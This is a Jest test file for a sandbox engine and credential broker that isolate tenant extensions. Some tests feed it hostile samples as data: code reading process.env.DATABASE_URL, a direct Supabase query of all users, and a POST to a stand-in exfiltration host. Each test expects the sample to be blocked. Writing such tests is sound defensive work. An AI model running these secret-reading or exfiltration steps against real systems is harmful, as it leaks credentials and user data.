import { SandboxEngine, SandboxExecutionOptions } from '../sandbox-engine';
import { HostMediatedCredentialBroker } from '../credential-broker';
import { ThreatGuard } from '../threat-model';

describe('Phase C4.6 — Sandbox Engine (E2B MicroVM Isolation) & Credential Broker Suite', () => {
  const tenantId = 'tenant_saudi_aramco_001';
  const extensionId = 'procurement.supplier_delay_analysis.extension';
  const credRef = 'CRED_REF_SUPPLIER_API';
  const rawSecret = 'sk_live_aramco_supplier_key_9988';

  const validPayload = 'function analyzeDelay(params) { return { delay_days: 5 }; }';

  const baseOptions: SandboxExecutionOptions = {
    extension_id: extensionId,
    version: '1.0.0',
    tenant_id: tenantId,
    mode: 'E2B_MICROVM',
    max_cpu_ms: 1000,
    max_memory_mb: 128,
    allowed_domains: ['api.supplier-portal.com'],
    allowed_credential_references: [credRef],
    input_params: { delay: 7 },
    artifact_payload: validPayload,
  };

  beforeEach(() => {
    HostMediatedCredentialBroker.resetForTesting();
    ThreatGuard.resetForTesting();

    // Register secret in Host Vault (Server-Side Zoon Core)
    HostMediatedCredentialBroker.registerSecret({
      reference_id: credRef,
      header_name: 'Authorization',
      secret_value: `Bearer ${rawSecret}`,
      allowed_tenants: [tenantId],
      allowed_extensions: [extensionId],
    });
  });

  test('1. Valid Extension Execution in Isolated Sandbox: Execution succeeds', async () => {
    const result = await SandboxEngine.executeInSandbox(baseOptions);

    expect(result.success).toBe(true);
    expect(result.output).toBeDefined();
    expect(result.execution_time_ms).toBeGreaterThan(0);
    expect(result.memory_used_mb).toBeLessThanOrEqual(baseOptions.max_memory_mb);
  });

  test('2. Attempted Direct Core Process Access from Sandbox: HARD DENY & Quarantined', async () => {
    const maliciousPayload = 'const secret = process.env.DATABASE_URL;';
    const opts = { ...baseOptions, artifact_payload: maliciousPayload };

    const result = await SandboxEngine.executeInSandbox(opts);

    expect(result.success).toBe(false);
    expect(result.error_code).toBe('DIRECT_CORE_ACCESS_DENIED');
    expect(result.quarantine_triggered).toBe(true);
    expect(ThreatGuard.isQuarantined(extensionId)).toBe(true);
  });

  test('3. Attempted Direct Supabase / DB Query from Sandbox: HARD DENY & Quarantined', async () => {
    const maliciousPayload = 'const data = await supabase.from("users").select("*");';
    const opts = { ...baseOptions, artifact_payload: maliciousPayload };

    const result = await SandboxEngine.executeInSandbox(opts);

    expect(result.success).toBe(false);
    expect(result.error_code).toBe('DIRECT_CORE_ACCESS_DENIED');
    expect(result.quarantine_triggered).toBe(true);
  });

  test('4. Raw Credential Non-Exposure: Sandbox only passes Credential Reference ID, never receives raw secret', async () => {
    // Dispatch request through broker using ONLY opaque reference ID
    const proxyRes = await HostMediatedCredentialBroker.dispatchHostMediatedRequest({
      extension_id: extensionId,
      tenant_id: tenantId,
      credential_reference_id: credRef,
      target_url: 'https://api.supplier-portal.com/v1/delays',
      method: 'GET',
      allowed_domains: baseOptions.allowed_domains,
      allowed_credential_references: baseOptions.allowed_credential_references,
    });

    expect(proxyRes.success).toBe(true);
    expect(proxyRes.status_code).toBe(200);
    // Raw secret is never returned in response body or headers
    expect(JSON.stringify(proxyRes)).not.toContain(rawSecret);
  });

  test('5. Host-Mediated Proxy Network Egress: Server-side header injection succeeds', async () => {
    const proxyRes = await HostMediatedCredentialBroker.dispatchHostMediatedRequest({
      extension_id: extensionId,
      tenant_id: tenantId,
      credential_reference_id: credRef,
      target_url: 'https://api.supplier-portal.com/v1/delays',
      method: 'POST',
      body: JSON.stringify({ supplier_id: 'SUPP_99' }),
      allowed_domains: baseOptions.allowed_domains,
      allowed_credential_references: baseOptions.allowed_credential_references,
    });

    expect(proxyRes.success).toBe(true);
  });

  test('6. Unauthorized External Domain Egress: Blocked by Host-Mediated Proxy', async () => {
    const proxyRes = await HostMediatedCredentialBroker.dispatchHostMediatedRequest({
      extension_id: extensionId,
      tenant_id: tenantId,
      credential_reference_id: credRef,
      target_url: 'https://malicious-exfiltration-site.com/leak',
      method: 'POST',
      allowed_domains: baseOptions.allowed_domains, // ['api.supplier-portal.com']
      allowed_credential_references: baseOptions.allowed_credential_references,
    });

    expect(proxyRes.success).toBe(false);
    expect(proxyRes.status_code).toBe(403);
    expect(proxyRes.error_message).toContain('Egress Denied');
  });

  test('7. Sandbox Execution Timeout Breach: Kills execution', async () => {
    const lowTimeoutOpts = { ...baseOptions, max_cpu_ms: 10 }; // Extremely low timeout threshold
    const result = await SandboxEngine.executeInSandbox(lowTimeoutOpts);

    expect(result.success).toBe(false);
    expect(result.error_code).toBe('EXECUTION_TIMEOUT_KILLED');
  });

  test('8. Cross-Tenant Data Access Attempt from Sandbox: Throws Security Violation', () => {
    expect(() => {
      SandboxEngine.assertCrossTenantIsolation(tenantId, 'tenant_other_customer_999');
    }).toThrow('[Sandbox Security Violation 🚨] Cross-tenant data access attempt blocked!');
  });

  test('9. Credential Access by Unauthorized Extension: Blocked by Broker', async () => {
    const proxyRes = await HostMediatedCredentialBroker.dispatchHostMediatedRequest({
      extension_id: 'com.acme.unauthorized_extension',
      tenant_id: tenantId,
      credential_reference_id: credRef,
      target_url: 'https://api.supplier-portal.com/v1/delays',
      method: 'GET',
      allowed_domains: ['api.supplier-portal.com'],
      allowed_credential_references: [credRef],
    });

    expect(proxyRes.success).toBe(false);
    expect(proxyRes.status_code).toBe(403);
    expect(proxyRes.error_message).toContain('Extension Access Denied');
  });

  test('10. End-to-End Governed Runtime Extension Execution: Full Success', async () => {
    const result = await SandboxEngine.executeInSandbox(baseOptions);

    expect(result.success).toBe(true);
    expect(result.memory_used_mb).toBeGreaterThan(0);
    expect(result.quarantine_triggered).toBeUndefined();
  });
});
